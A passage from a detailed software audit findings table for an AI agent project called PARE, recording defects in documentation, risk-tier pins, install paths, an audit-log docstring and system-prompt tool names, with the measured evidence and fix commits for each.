agent_core citations exist; only `risk_pool.py` (4) and `agent.py` (1) are stale. `cli.py` (13 cites), `client.py` (5), `daemon.py` (2) and `runtime.py` (1) are all still exact, because those files did not move at the cited spans. The defect is therefore NOT "citing a dependency" as a practice — it is that nothing re-checks the citations when the pin moves. FIX, same shape as W7/W8: name the mechanism (`RiskAwareToolPool.call_tool`'s gate and post-decision critical re-check; `Agent.handle_other`'s no-op default) and drop the line numbers. Do NOT renumber to `:513-521`/`:586-587`/`:152` — v1.14 resets that clock again. Reviewer filed the approval.py and test sites as F1/F2; synthesis merged them and added the `pare/agent.py` site, which the reviewer's `risk_pool\.py:` regex could not see. Dispatch 51. | `pare/tui/widgets/approval.py:34,37`; `tests/test_tui_approval.py:14,204`; `pare/agent.py:515` **FIXED 2026-11-29 in `141ac60`.** All five sites now cite `RiskAwareToolPool.call_tool`'s gate and post-decision critical re-check, and `Agent.handle_other`'s no-op, by NAME; none renumbered. The `pare/agent.py` site's comment records what made it worst -- the line it gave now lands on `handle_command`, which raises NotImplementedError, the opposite of what the sentence claims. **A POST-FIX SWEEP FOUND FOUR CITATIONS THIS ROW'S CENSUS DID NOT LIST, AND THEY ARE CORRECT:** `pare/agent.py:982`, `pare/repeat_guard.py:84`, `tests/test_repeat_guard.py:103`, `tests/test_handle_chat.py:548` all cite `risk_pool.py:499-500`, and against installed 1.13.1 `:499` and `:500` are exactly `arguments[RESERVED_SLUG_ARG] = slug` and `arguments[RESERVED_DRIVE_ID_ARG] = spec.artifact_drive_id` -- the two lines they claim. So the census was right to exclude them and they are NOT fixed here; they are simply the next four to break. Recorded because this row's own conclusion is that the defect is "nothing re-checks the citations when the pin moves": the cheap mitigation is to grep `agent_core/.*\.py:[0-9]` as part of any pin bump, which no commit in either repo will prompt. | Low |
| W10 | `README.md:41` heads a section "Two guards, because prose alone won't hold the model to it" and its second bullet (`:46-49`) describes operator handback as firing "when it is stuck, or when it is about to commit to one of several near-duplicate candidates". **There are FOUR handback triggers, not two.** All four call the same `_settle_and_handback` helper (`pare/agent.py:674`): `:736` unavailable-worker (gated by `UNAVAILABLE_HANDBACK_AFTER = 2` at `:662`), `:753` disambiguation (`disambig_question` at `:751` — the "near-duplicate candidates" case), `:789-790` poll-failure (`poll_failure_question`, gated by `POLL_FAILURE_LIMIT`), and `:814` repeat-guard spin (`spin_question` at `:812` — the "stuck" case). The two the README names are the spin and the disambiguation; unavailable-worker and poll-failure are absent. **The HEADING is accurate and is not the defect** — there genuinely are two guard MODULES, `pare/repeat_guard.py` and `pare/handback.py`, and grouping by module is the right call. The defect is narrower: the handback bullet enumerates two of its four triggers, so a reader learns the mechanism exists but not that it covers an unavailable worker or a repeatedly-failing poll — the two cases most likely to strand an operator who does not know to expect a handback. FIX: describe the guard by its property (PARE ends its turn with a question rather than guessing) instead of enumerating triggers, which is the stop-the-clock shape — a list of four rots on the fifth. **The step-6a reviewer filed this as "the implicit claim 'these are the only two' is imprecise — there are at least four distinct guard mechanisms", which is wrong at the level it claims; refuted as filed and re-filed narrowly by synthesis.** Step 6a. | `README.md:41,46-49` (vs `pare/agent.py:736,753,789,814`) **FIXED 2026-11-29 in `141ac60`.** Re-counted first: `_settle_and_handback` has four call sites in `pare/agent.py`, confirming this row against the current file. The bullet now states the property -- wherever PARE would otherwise have to guess, it ends its turn with a question -- and names `pare/handback.py` and its call sites as the enumeration, because a list of four rots on the fifth. It also records which two the old text omitted and why that mattered: an unavailable worker and a repeatedly failing poll are the cases most likely to strand an operator who does not expect a handback. The "Two guards" HEADING is accurate and was left alone, as this row says. | Low |
| W11 | **LIVE CONFIG CARRIES STALE `risk_pool.py` CITATIONS, AND W9's CENSUS COULD NOT SEE THEM.** `workers.yaml:128` explains the hardware floor with "RiskAwareToolPool gates only high and critical (`risk_pool.py:386`)" — but `:386` is `tier_source=None,`, the tail of a telemetry record, with `# --- ungated proxies ---` at `:388`. The real gate is `risk_pool.py:513` `if effective in ("high", "critical"):`. `workers.yaml:205` explains critical semantics with "(`risk_pool.py:387`, `:454`, `:463`)": `:387` is a BLANK LINE, while `:454` (`async def call_tool`) and `:463` (`_resolve_declared`) are both accurate — so the citation is partly stale, the hardest kind to notice. Neither comment cites where its claims actually live: "can never be session-approved" is `:514`, the typed-justification requirement is `:586`. **THIS IS THE SAME CLASS AS W8/W9 AND THE FIFTH BROKEN-RULER INSTANCE.** W9 reported "26 agent_core citations, only 5 stale" and listed sites in `pare/` and `tests/` only; `workers.yaml` is YAML, so a census scoped to Python files could not see it. A full-repo census run for this finding found ~60 `risk_pool.py:NNN` citations, the great majority in `docs/superpowers/` specs and plans. **Those are NOT in scope**: a dated plan citing the code as it stood is a historical record, not a live pointer, and treating them as rot would be wrong. `workers.yaml` IS in scope because it is read at runtime and its comments tell an operator how gating behaves NOW. FIX SHAPE (stop the clock): cite the FUNCTION, not the line — `risk_pool.RiskAwareToolPool.call_tool`'s gate — since a name survives the pin bump that broke W9's five. Step 7b-i; found by synthesis while re-adjudicating the reviewer's clean result. | `workers.yaml:128,205` **FIXED 2026-11-29 in `141ac60`**, both comments, by naming `RiskAwareToolPool.call_tool` and `_resolve_declared` and dropping the line numbers. The `:205` comment records what this row identifies as the hardest case to notice: its citation was PARTLY stale, one of the three line numbers having become a blank line while the other two still happened to be right. Scope kept as this row sets it -- `workers.yaml` is in, because it is read at runtime and its comments tell an operator how gating behaves now; the ~60 citations in dated `docs/superpowers/` plans are historical records and were not touched. | Low |
| W12 | The hardware design spec asserts a pin that does not exist. `docs/superpowers/specs/2026-09-12-pare-hardware-mcp-design.md:125-126`, section B6: "`console_send` is tier `high`, **pinned as `hardware_console_send`**, and sits outside the flash pin patterns." MEASURED: `grep -n 'console_send' workers.yaml` returns NOTHING. The `risk_overrides` list pins `hardware_flash_*`, `hardware_erase_*`, `hardware_write_*`, `hardware_glitch_*`, `hardware_power_set`, `hardware_power_cycle`, `hardware_console_detect_baud_cycling` and `hardware_power_status` — not `hardware_console_send`. **BEHAVIOURALLY INERT TODAY, and that must be stated so nobody mistakes this for an open gate:** `risk_default: high` (`workers.yaml:133`) is applied as a RATCHET by `_resolve_declared` — `if _TIER_ORDER[floor_high] > _TIER_ORDER[declared]: declared = floor_high`, whose comment notes the floor "is derived from the operator's own workers.yaml, not from anything the worker advertised". So a worker advertising `low` for `console_send` is raised to `high` anyway, and the pin would set the same tier the floor already guarantees. What IS lost is the pin's second purpose, stated in `workers.yaml:197-201`: the pin list is what the coverage test reconciles tool NAMES against, so it "forces the tool names to be reconciled against these patterns rather than shipped past them". An unpinned tool is invisible to that reconciliation. FIX: either add the pin the spec claims, or correct B6 to say the floor carries it — not both. Step 7b-i. | `docs/superpowers/specs/2026-09-12-pare-hardware-mcp-design.md:125-126` vs `workers.yaml` risk_overrides **FIXED 2026-11-29 in `141ac60` BY ADDING THE PIN, not by retracting the spec**, so the design document's assertion becomes true rather than weaker. **INERTNESS VERIFIED BEFORE THE CHANGE, NOT ASSUMED,** which matters because this edits live config that gates hardware writes: the floor already ratchets `console_send` to `high` via `_resolve_declared`, and `RiskGate`'s contract is that only a pattern producing a HIGHER tier than the declared one wins -- measured through the real gate with the real `risk_overrides` list, `declared=high` stays `high` and `declared=critical` STAYS CRITICAL, so the pin cannot lower anything. **ONE CORRECTION TO THIS ROW'S REASONING:** it argues the pin's value is that the coverage test reconciles tool names against the pin list. That reconciliation does not run for hardware today, and `workers.yaml`'s own comment above the section says why -- the contract package is not installed in this venv and the coverage test's `_CONTRACT_MODULES` has no `hardware` entry, so these pins are reported as unchecked rather than failing. (**CORRECTED while fixing W14:** that file holds both pre-existing suite failures, but the pin test is not the one failing on `ModuleNotFoundError` -- measured, `test_every_pin_matches_at_least_one_real_tool` fails at `assert installed` with `set()`, because NO worker contract package is importable in this venv. So no pin of any worker is checked here, not just hardware's; the `pare_frida_mcp` import error belongs to `test_readonly_frida_tools_auto_execute_under_low_floor`. **CORRECTED AGAIN 2026-11-29, and this is the half that matters: "HERE" MEANS THIS VENV ONLY, NOT CI.** `.github/workflows/test.yml` has a dedicated step that pip-installs the frida, static and mitm contract packages from git before `pytest`, precisely so this guard runs, and its comment states the reason -- the test "deliberately FAILS rather than skips when no contract package is installed -- an unchecked run must not look identical to a verified one". So the pin check is LIVE where it counts and dark only in a local run, and the design anticipated this exact failure. My earlier phrasing here implied a standing gap in protection; there is none. Gating itself never depended on the test: measured against the real `workers.yaml`, `frida_execute_script` and `mitm_inject_request` resolve `critical` and `frida_write_memory` `high` even when the worker advertises `low`. What the guard does catch is a TYPO, and that hazard is real -- measured, replacing the pin with `frida_execute_scrpt` drops the effective tier from `critical` to `low`.) So the pin buys nothing today and buys the row's stated benefit once that map gains a `hardware` entry; the comment at the site says exactly that, rather than implying coverage that does not exist. | Low |
| W13 | **THE MITM COMMENT ENUMERATES TWELVE TOOLS AGAINST THE "ELEVEN" IN ITS OWN SENTENCE, AND IT WAS WRONG WHEN WRITTEN.** `workers.yaml:85-91` opens "ELEVEN tools" (`:85`) and then enumerates them: "five reads plus list_rules are wire tier low" (`:87`), "delete_rule/clear_rules are also low (they mutate)" (`:87-88`), "add_blocking_rule/add_modification_rule/replay_flow are high" (`:88-89`), "inject_request is critical" (`:89`) — 5 + 1 + 2 + 3 + 1 = **12 tools, 8 of them low**. MEASURED from the installed worker's contract source (`pare-mitm-mcp` HEAD `93411ec`, `src/pare_mitm_mcp/contract.py:32-79`): **11 tools — 7 low, 3 high, 1 critical**. The reads are `list_flows` (`:33`), `get_flow` (`:42`), `search_flows` (`:47`) and `capture_health` (`:52`) — FOUR; `list_rules` (`:57`) is the fifth low tool, not a sixth, so "five reads plus list_rules" counts it twice. **NOT DRIFT — WRONG WHEN WRITTEN, which is a new mechanism for this class.** W8/W9/W11 are all "exact when written, then the cited file moved underneath it"; this literal was false on the day it was committed. `d7a7f75` (Sat Sep 5 00:13:18 2026), whose subject line is *"docs(workers): correct the mitm worker's tool count and risk profile"*, replaced "Four read-only tools… All wire tier low" with this sentence — while the contract had already carried 11 tools / 7 low since `pare-mitm-mcp` `711fed3` (Sun Aug 23 2026), verified by re-counting `TOOL_SPECS` at `711fed3` and `7c9bb6f` (11 tools, 7 low, at both). So the commit that corrected one count introduced another in the same breath, and it has stood since. The CORRECT wording already exists in the repo, written 17 hours later: `docs/mitm-quickstart.md:18-19` — "Four read the capture, `list_rules` reads the rule set" (commit `9a59641`, Sep 5 17:44:59 2026) — so the fix is a transcription, not a derivation. **THE REVIEWER MARKED THIS STATEMENT `MATCHES`** and listed five tools as the evidence (`list_flows`, `get_flow`, `search_flows`, `capture_health`, `list_rules`): evidence for a five-tool claim, against a sentence that names six. Refuted on re-adjudication. FIX SHAPE (stop the clock): drop the count and the enumeration, name the live command — `/worker tools mitm` — which is the rule the project already states for itself at `docs/superpowers/specs/2026-09-04-dynamic-worker-loading-design.md:863-864` ("Tool counts are read live from `status()`, never hardcoded — §8.8 is what happens when a count is written down and then drifts"). Step 7b-ii; found by synthesis while re-adjudicating the reviewer's clean result. | `workers.yaml:85-91` (vs `pare-mitm-mcp/src/pare_mitm_mcp/contract.py:32-79`) **FIXED 2026-11-29 in `96e9337`, BY REMOVING THE COUNT AND THE ENUMERATION,** as this row prescribes: the comment now names `/worker tools mitm` and carries no literal to rot. Re-counted first, and the row is exactly right -- `pare-mitm-mcp` at `93411ec` declares 11 `ToolSpec`s, 7 low / 3 high / 1 critical, with FOUR reads (`list_flows`, `get_flow`, `search_flows`, `capture_health`) and `list_rules` the fifth low tool, so "five reads plus list_rules" counted it twice and enumerated twelve against its own "ELEVEN". **ONE CORRECTION TO THIS ROW'S METHOD:** it says the count was "MEASURED from the installed worker's contract source". `pare_mitm_mcp` is NOT installed in this venv -- no worker contract package is -- so that measurement was read from the repo working tree, which is what I re-counted. The conclusion is unaffected; the provenance claim was wrong. | Low |
| W14 | **THREE OF MITM'S FOUR OPERATOR PINS SIT UNDER THE HARDWARE "FORWARD-DECLARED" HEADING, WHOSE COMMENT IS FALSE FOR THEM.** `workers.yaml:191-193` reads "mitm is not read-only: these four mutate or forge traffic. Pinned so their gating does not rest solely on what the worker advertises over the wire" — and exactly ONE pin follows it: `:194` `- ["mitm_inject_request", "critical"]`. The other three are at `:220-222` (`mitm_add_blocking_rule`, `mitm_add_modification_rule`, `mitm_replay_flow`), past the entire hardware block, with no heading of their own. The heading they therefore fall under is `:196` `# --- hardware (pare-hardware-mcp), FORWARD-DECLARED ---`, whose body (`:197-202`) says "its contract package is not installed in this venv and the coverage test's `_CONTRACT_MODULES` has no "hardware" entry, so **these pins** are reported as unchecked rather than failing. Install the package AND add "hardware" to that map to turn **this section** into a hard check". Both clauses are false for the three mitm pins: `_CONTRACT_MODULES` HAS a mitm entry — `tests/test_risk_overrides_coverage.py:36` `"mitm": "pare_mitm_mcp.contract"` — so in any checkout that followed the install step this same file prescribes (`:93-94`, and `docs/mitm-quickstart.md:57`) those three pins are HARD-CHECKED by `test_every_pin_matches_at_least_one_real_tool` (`:54-96`; the owner is selected at `:64` by `pattern.startswith(f"{w}_")`). **BEHAVIOURALLY INERT, and that must be stated so nobody reads it as an open gate:** `fnmatch` matches on the pattern, not on where in the file it sits, and all four pins were MEASURED to hold — against a worker advertising no tier and a worker advertising `low` for every tool, `mitm_inject_request` resolves `critical` and the other three resolve `high` (measured against `WorkerRegistry.load(workers.yaml)` + `RiskGate(overrides=reg.risk_overrides())` + `resolve_declared_tier`). THE CONSEQUENCE IS THE PRUNING HAZARD W12 NAMED: the pin list is what the coverage test reconciles tool NAMES against, and three live mitm pins filed beneath "FORWARD-DECLARED … contract package is not installed" are exactly what a maintainer tidying forward declarations deletes. CAUSE, named from the diffs: `054d970` (Sep 5 2026) added all four mitm pins contiguous under `:191-193`; `2e7b894` (Sep 6 2026) inserted the hardware block between `mitm_inject_request` and the remaining three. FIX: move `:220-222` back under `:191-193`, or give them their own heading — the hardware comment needs no rewording once they are out from under it. **The reviewer cited `:194`, `:220`, `:221` and `:222` correctly and did not remark on the split.** Step 7b-ii; found by synthesis. | `workers.yaml:191-194` + `:196-202` + `:220-222` **FIXED 2026-11-29 in `96e9337`.** All four mitm pins now sit under the mitm heading, and the heading records why they moved and that `fnmatch` never cared where they sat. **INERTNESS MEASURED RATHER THAN ASSERTED:** 12 tier resolutions -- `inject_request`, the three `high` pins, plus unpinned `list_flows` and `delete_rule` as controls, each against a worker advertising nothing and one advertising `low` -- captured through `WorkerRegistry.load` + `RiskGate` BEFORE the move and byte-identical after. The baseline was asserted non-empty first, because a comparison against an emptied collection is the vacuous-assertion shape this audit has already been bitten by. **ONE CORRECTION:** this row says the three pins "are HARD-CHECKED by `test_every_pin_matches_at_least_one_real_tool` in any checkout that followed the install step", which is true as worded but satisfied by no checkout here -- measured, that test fails at `assert installed` with `set()`, because NO worker contract package is importable in this venv. So in this LOCAL checkout every pin is unchecked, not merely hardware's -- but **NOT in CI**, which installs the three contract packages in a dedicated step for exactly this test, so the row's "in any checkout that followed the install step" describes CI accurately. The gap is a local-venv gap: a pin typo is caught on a PR and not by a local `pytest`. Same correction applied to the note on W12, which I had written as though the guard were dark everywhere. | Low |
| W15 | **THE OPERATOR'S INSTALL COMMAND — IN LIVE CONFIG AND IN THE ERROR MESSAGE THAT PRINTS AT THE MOMENT THEY NEED IT — POINTS AT A PATH THAT DOES NOT EXIST.** `pare/commands/mitm.py:12-14` is the `_NOT_FOUND` constant: "pare-mitm-daemon not found — install the worker into this venv: pip install -e ~/Projects/pare-mitm-mcp". It is yielded verbatim to the operator at `:65`, on the `/mitm up` / `/mitm down` path that `_launch_daemon`'s `except FileNotFoundError` (`:32-33`) raises into (`:64-66`). `workers.yaml:94` carries the same string. MEASURED: `ls /home/edible/Projects` → "No such file or directory"; the four worker repos live at `/mnt/secondary/projects/pare-{frida,static,mitm,hardware}-mcp`. So the single command handed to the operator when the worker is missing cannot run. THE MECHANISM IS THE SHARP PART: `af2e082` (Sat Sep 5 00:07:40 2026) migrated the three MACHINE-read paths in `workers.yaml` — `command: /home/edible/Projects/PARE/.venv/bin/pare-{frida,static,mitm}-mcp` → `/mnt/secondary/projects/PARE/...` — and left the two HUMAN-read `~/Projects/...` hints in the SAME FILE (`:75`, `:94`) untouched. The migration fixed what a program reads and skipped what a person reads. `pare/commands/mitm.py:12-14` predates the move (`f518b22`, Aug 1 2026) and was correct when written, so this is the W8/W9/W11 drift class by a new route. CENSUS, so a later dispatch does not file ten rows off one grep (`grep -rn '~/Projects' .`): **LIVE and in scope, 10 sites** — `pare/commands/mitm.py:14`, `workers.yaml:75` and `:94`, `tests/test_handback_schema.py:39` (the `importorskip` reason an operator reads when the static schema-drift guard skips), and six in `docs/mitm-quickstart.md` (`:57`, `:76`, `:98`, `:113`, `:207`, `:313`). **OUT OF SCOPE, per the W11 ruling — 67 further hits in `docs/superpowers/`** dated plans and specs, which record the paths as they stood and are historical, not live pointers. **FOUND ADJACENT TO THE SURFACE, NOT ON IT:** the brief scoped step 7b-ii to tier resolution, and this is an install hint in two of its files. It is filed because of what it says about this audit's own method — dispatch 30 declared `pare/commands/mitm.py` complete at zero findings while quoting this exact string twice (`findings.md:2231`, `established_context.md:3749`), treating the path as a pointer to follow out of the repo rather than a claim to verify. Step 7b-ii; found by synthesis. **FIVE MORE ACTIONABLE SITES ADDED BY STEP 6c (2026-11-26), and the non-existence RE-MEASURED rather than inherited:** `ls -d /home/edible/Projects` -> `No such file or directory`. `docs/mitm-quickstart.md` sends the operator to that tree at **`:57`** (`.venv/bin/pip install -e ~/Projects/pare-mitm-mcp --no-deps`), **`:76`** and **`:98`** (`~/Projects/pare-mitm-mcp/.venv/bin/mitmweb`), **`:113`** (`~/Projects/PARE/.venv/bin/pare-mitm-daemon up`) and **`:207`** (`~/Projects/PARE/.venv/bin/python -c ...`). Note `:113` and `:207` point at **PARE's own venv** under the wrong root, so the error is `No such file or directory` on a path the operator is standing in a working copy of. `:313` is EXCLUDED: it quotes the error message text, which is what the operator actually sees, so it is correct as a quotation — the distinction matters because a fix that rewrites all six breaks the one that was right. The real tree is `/mnt/secondary/projects/` (measured: `/mnt/secondary/projects/pare-mitm-mcp` exists, and W13 already measured that worker's contract from it). Reviewer handled this correctly as new sites of a filed finding rather than a new finding. | `pare/commands/mitm.py:12-14` (+ `workers.yaml:94`; `docs/mitm-quickstart.md:57,76,98,113,207`; census above) **FIXED 2026-11-29 in `96e9337`, ALL 10 LIVE SITES,** and the census boundary was kept exactly as this row and W11 set it -- the 67 hits in dated `docs/superpowers/` plans are historical and were not touched. Paths verified by the read-only half of the command before being handed over, per the standing rule: `/mnt/secondary/projects/pare-{mitm,static}-mcp/pyproject.toml` and `/mnt/secondary/projects/PARE/pyproject.toml` all exist, the worker's `[project.scripts]` really does provide `pare-mitm-daemon`, and the quickstart's `mitmweb` path is executable. **THE MESSAGE IS REACHABLE TODAY, which this row does not say:** `pare-mitm-daemon` is absent from this venv, so `/mitm up` hits `_NOT_FOUND` now, not hypothetically. Two guards added, both RED-verified against the pre-fix path, and both asserting RELATIONSHIPS so the next host migration fails them instead of editing them: the hint's path must be a real directory containing a `pyproject.toml`, and `docs/mitm-quickstart.md` must quote whatever `_NOT_FOUND` currently says. The first is precisely the check the original migration lacked. | Low |
| W16 | **THE AUDIT LOG MODULE'S DOCSTRING DESCRIBES A LAYOUT PARE HAS NEVER HAD, AND IT IS THE FIRST PLACE AN AUDITOR LOOKS.** `agent_core/workers/audit.py:1-5` reads "Per-project; PARE creates one AuditLog per active project, writing to `~/.local/share/pare/projects/{project}/audit/audit-YYYY-MM-DD.jsonl`." Both halves are false. (1) PARE creates exactly ONE `AuditLog`, at `pare/agent.py:210` `audit_log=AuditLog(self.config.audit_dir)`, inside the single `PareAgent` the daemon builds (`pare/__main__.py:9`); a full-repo census of constructions — `grep -rn 'AuditLog(' --include=*.py pare/ scripts/ bench/` — returns that line plus two in scripts (`smoke_networked_frida.py:61`, `live_worker_lifecycle.py:71`), each a one-off into a tmp dir, and nothing per-project anywhere. (2) The path has no `projects/{project}/` segment: `pare/config.py:39-41` defaults `audit_dir` to `Path.home() / ".local" / "share" / "pare" / "audit"`, and MEASURED, `~/.local/share/pare/` contains exactly one entry, `audit/` — there is no `projects/` directory and never has been. **WHY IT MATTERS RATHER THAN BEING COSMETIC:** the capture store IS per-project (`.pare/capture.db` by walk-up, `seeds.md`), so "per-project" is a plausible model for a reader of this codebase to carry over, and `agent_core/workers/types.py:343` reinforces it — "One row in PARE's **per-project** audit log." An auditor following either docstring looks in a directory that does not exist, finds nothing, and the correct conclusion available to them is "no audit log", not "wrong path". The accurate statement does exist in the repo: `QUICKSTART.md:124-125` gives the real default. **THIS IS A CLAIM MADE IN THE SHARED LIBRARY ABOUT ITS CONSUMER** — the W8/W9/W11 class inverted: not a stale citation INTO agent_core, but agent_core asserting PARE's behaviour. FIX SHAPE (stop the clock): the library should not describe its consumer's layout at all — state the contract (a directory in, one dated JSONL per UTC day out) and let PARE's own docs own the path, since a library docstring cannot be kept true across consumers. Reviewer's F4, verified in full and confirmed. Step 7c-iii. | `agent_core/workers/audit.py:1-5` and `types.py:343` (vs `pare/agent.py:210`, `pare/config.py:39-41`) | **HALF FIXED 2026-11-28 in agent_core `v1.13.1`, AND THE OTHER HALF WAS MADE WORSE BY THE SAME EDIT.** Claim (2), the bogus `projects/{project}/` path, is gone -- the docstring now says the directory belongs to the caller and names no path, which is the stop-the-clock shape since the path cannot then rot again. **Claim (1) SURVIVED, in a docstring I rewrote while this row was open in front of me:** the replacement still reads "PARE creates one AuditLog per active project", which this row already establishes is false (exactly one, at `pare/agent.py:210`, inside the single `PareAgent` the daemon builds). Rewriting a docstring to fix one false sentence and copying the other one forward is worth recording as its own lesson: the edit was aimed at the path and never re-read the sentence around it. Deferred to the agent_core bundle with W17 rather than taking another release for a docstring; the remaining fix is to drop "per active project" or say "one per consuming application". | Low |
| W17 | **AN AUDIT FIELD'S DOCSTRING PROMISES REDACTION THAT EXISTS NOWHERE IN EITHER REPO.** `agent_core/workers/types.py:351-352` declares `args: dict[str, Any]` with the docstring "PARE-controlled redaction is applied before storing here." MEASURED: `grep -rniE redact` over `pare/`, `scripts/`, `bench/` and the whole installed `agent_core/` returns exactly two lines — this docstring, and `agent_core/utils/sanitizer.py:93` `text = text.replace(guid, "[REDACTED]")`, which strips a boundary GUID out of model-facing content and has nothing to do with audit arguments (and is itself unused by PARE — see X8). **There is no redaction function, so there is no caller that could have forgotten to call one.** What actually reaches the field is verbatim: `snapshot = copy.deepcopy(arguments)` at `risk_pool.py:456` (re-taken at `:501` after the artifact slug/drive-id injection), carried through `_emit` to `args=snapshot` at `:717`, and written by `AuditLog.append` as `entry.model_dump_json()` (`audit.py:30`). So every gated and auto-executed dispatch records its arguments exactly as the model supplied them. **THE PHRASING IS THE DEFECT'S MECHANISM:** "PARE-controlled" places the duty on the consumer, which is how a library docstring can assert a safety property that holds nowhere — agent_core is not wrong about its own code, and PARE never knew it had been assigned the job. This is the "safe because Y" class the audit has already filed twice (W4, W7): a docstring asserting a protection, passing every test, with no protection behind it. **IT COMPOUNDS S5 and it is why that row is not purely theoretical:** the file is world-readable at `0664` (measured), and what it contains is unredacted tool arguments. FIX: either implement redaction in PARE and name the function in the docstring, or change `:352` to state plainly that arguments are stored verbatim and that the file's permissions are the only control — the second being the honest one unless the first is built. Reviewer's F2, verified and confirmed; its citation of `:717` for the absence is right, and the census extending it to both repos is synthesis's. Step 7c-iii. | `agent_core/workers/types.py:351-352` (vs `risk_pool.py:456,501,717`, `audit.py:30`) | Low |
| W18 | **THE SYSTEM PROMPT TELLS THE MODEL TO CALL SEVEN TOOLS BY NAMES THAT DO NOT EXIST, ELEVEN TIMES, WHILE NAMING EIGHT OTHER TOOLS CORRECTLY IN THE SAME FILE.** Worker tools are exposed to the model under a prefixed name: `agent_core/workers/tool_factory.py:52` `prefixed = f"{worker.name}_{tool_name}"` and `:61` `_DynamicTool.name = prefixed` — and that `name` is what reaches the model, via `to_openai_schema()` in `executor.py:133-146`. `pare/prompts/system.md` names **frida's tools unprefixed** at eleven sites — `read_hook_events` (`:69`, `:94`, `:115`, `:116`), `attach` (`:90`, `:111`, `:112`, `:114`), `list_sessions` (`:93`, `:109`), `execute_script` (`:103`), `enumerate_processes` (`:112`), `enumerate_methods` (`:114`), `java_hook` (`:115`) — while the worker is `frida` (`workers.yaml:62`) and those tools are declared as `attach`, `execute_script`, `list_sessions`, `enumerate_methods`, `enumerate_processes`, `java_hook`, `read_hook_events` in `pare-frida-mcp`'s contract, so the model is offered `frida_attach`, `frida_execute_script`, and so on. **THE INTERNAL INCONSISTENCY IS THE TELL:** the same file names all eight hardware tools WITH their prefix — `hardware_bench_status`, `hardware_console_open`, `hardware_console_read`, `hardware_console_send`, `hardware_console_close`, `hardware_console_status`, `hardware_list_devices`, `hardware_power_cycle` — so one of the two groups must be wrong, and it is the frida group. The prompt also gives the frida workflow as a named sequence the model is told to follow: `:114-115` "`attach` → (`enumerate_methods` to resolve an overload if needed) → `java_hook` → have the operator trigger the in-app action → `read_hook_events`". **MEASURED: the prefixing convention is never stated in the prompt** — `grep -niE "prefix|worker_|\{worker\}|named after|qualified" pare/prompts/system.md` returns one line, `:135`, about `/`-prefixed slash commands — so nothing tells the model to prepend `frida_` itself. CONSEQUENCE: a model following the prompt's own sequence emits tool names absent from the schemas, costing rounds and feeding the repeat-guard churn O1 describes. MITIGATIONS, stated so the severity is auditable: the schemas are authoritative and are built live (`executor.py:133-146`, verified); `system.md:149-152` tells the model "Read the live list; do not recite a stale one"; and `frida` is `autoload: false` (`workers.yaml:68`), so the operator loads it deliberately. Hence **Low** — wasted rounds, not a wrong action. **THE FIX IS TEST-SAFE, which is why it has survived:** `tests/test_system_prompt.py:80` asserts `"execute_script" in p` and `:106` asserts `"read_hook_events" in f` — substring assertions that pass equally against `frida_execute_script`, so correcting the prompt breaks nothing. STOP-THE-CLOCK FIX: do not merely re-spell the eleven sites; add a test that extracts backticked tool-shaped names from `system.md` and asserts each is either a declarative tool or `{worker}_{tool}` for a worker in `workers.yaml`, so the next renamed tool fails a test rather than rotting. **RULED OUT as the fix: calling `render_tools_catalog()`.** `agent_core/prompts/builder.py:72-80` would emit the live, correctly-prefixed names (`:79` uses `f['name']`), and `pare/agent.py:394-400` does not call it — but that is a **documented, deliberate decline**, not an oversight: `PAL/pal/prompts/system.py:7-8` states "PAL keeps its hand-curated tool catalog here (grouped by purpose) rather than using framework's `render_tools_catalog` (alphabetical/registration-order)", and a census found NO caller in PARE, PAL or agent_core. Hand-curation is the accepted cost; naming tools that do not exist is the defect. **CENSUS BOUNDARY, stated rather than implied:** verified correct are hardware's eight prefixed names and `read_vault_doc` (a declarative tool, `pare/tools/read_vault_doc.py:19`, legitimately unprefixed — PARE's declarative set is exactly `publish_finding`, `read_vault_doc`, `static_analyze`). **CENSUS BOUNDARY NOW CLOSED, by step 6c (2026-11-26), in the reassuring direction:** `search_vault`, `search_capture` and `read_capture` were left unresolved here; all three are **framework builtins in agent_core, not worker tools**, so being unprefixed is CORRECT and the prompt names them right. `search_capture` is `agent_core/capture/tools.py:10` (`class SearchCapture(Tool)`, `name = "search_capture"`), `read_capture` is `:44`, and `search_vault` is `agent_core/tools/_framework.py:87`. Only worker tools pass through `tool_factory.py:52`'s prefixing, so nothing reaches the model as `capture_search_capture`. **The eleven frida sites remain the whole of the defect and the census is now complete.** **AND THE FIX HAS TWO CORRECTLY-WORDED SIBLINGS IN THIS REPO, found by the same step:** `docs/frida-quickstart.md:25-26` states "PARE registers its tools as `frida_<tool>`" and `docs/mitm-quickstart.md:38-39` states "Tools surface to the model prefixed: `mitm_list_flows`, `mitm_inject_request`, and so on." So the convention IS written down — in the documents the OPERATOR reads, and nowhere in the prompt the MODEL reads. That sharpens the finding rather than softening it, and it makes the fix a transcription (same shape as W13, whose correct wording also already existed). Reviewer returned a clean result on this question (its Q5 concluded prompt and schemas "are in agreement" because the prompt gives examples rather than an enumeration); the eleven named tools are what that reasoning stepped over. Step 3b. | `pare/prompts/system.md:69,90,93,94,103,109,111,112,114,115,116` (vs `agent_core/workers/tool_factory.py:52,61`, `workers.yaml:62`) **FIXED 2026-11-29 in `96e9337`, BOTH THE NAMES AND THE MISSING RULE.** Premise re-verified: `tool_factory.py` sets `_DynamicTool.name = f"{worker.name}_{tool_name}"`, and a full census of backticked snake_case tokens in the prompt confirms hardware's eight are prefixed while frida's were not. **COUNT CORRECTED: FOURTEEN occurrences, not eleven** -- this row counts lines, and several lines name two tools; `attach` alone appears four times and has no underscore, so it is invisible to a snake_case grep. **THE CENSUS IS CONFIRMED COMPLETE, by re-running it rather than by trusting it:** no mitm tool name appears in the prompt at all, `static_analyze` does not either, and the only other unprefixed tool-shaped tokens are `search_vault`/`search_capture`/`read_capture` (framework builtins) and `read_vault_doc` (declarative) -- all correct, as this row says. Fixed as the row asks, by property rather than by re-spelling: a new test derives worker names from `workers.yaml` and the declarative set from the `Tool` classes, then fails on any backticked snake_case token that is neither worker-prefixed nor allowlisted as a non-tool. RED-verified on six names AND re-verified against a single-name mutant, so it discriminates one regression and not only the original six. **A GAP IS STATED RATHER THAN IMPLIED:** the test cannot see a bare single-word tool name like `attach`, since no regex distinguishes it from English and no contract package is installed here to enumerate against. **AND MUTATION TESTING FOUND THE SECOND HALF UNTESTED:** deleting the new convention paragraph passed every other test in the file, so it has its own test asserting the `{worker}_{tool}` notation -- the string the mechanism itself is written in. `render_tools_catalog()` remains ruled out exactly as this row rules it out. | Low |
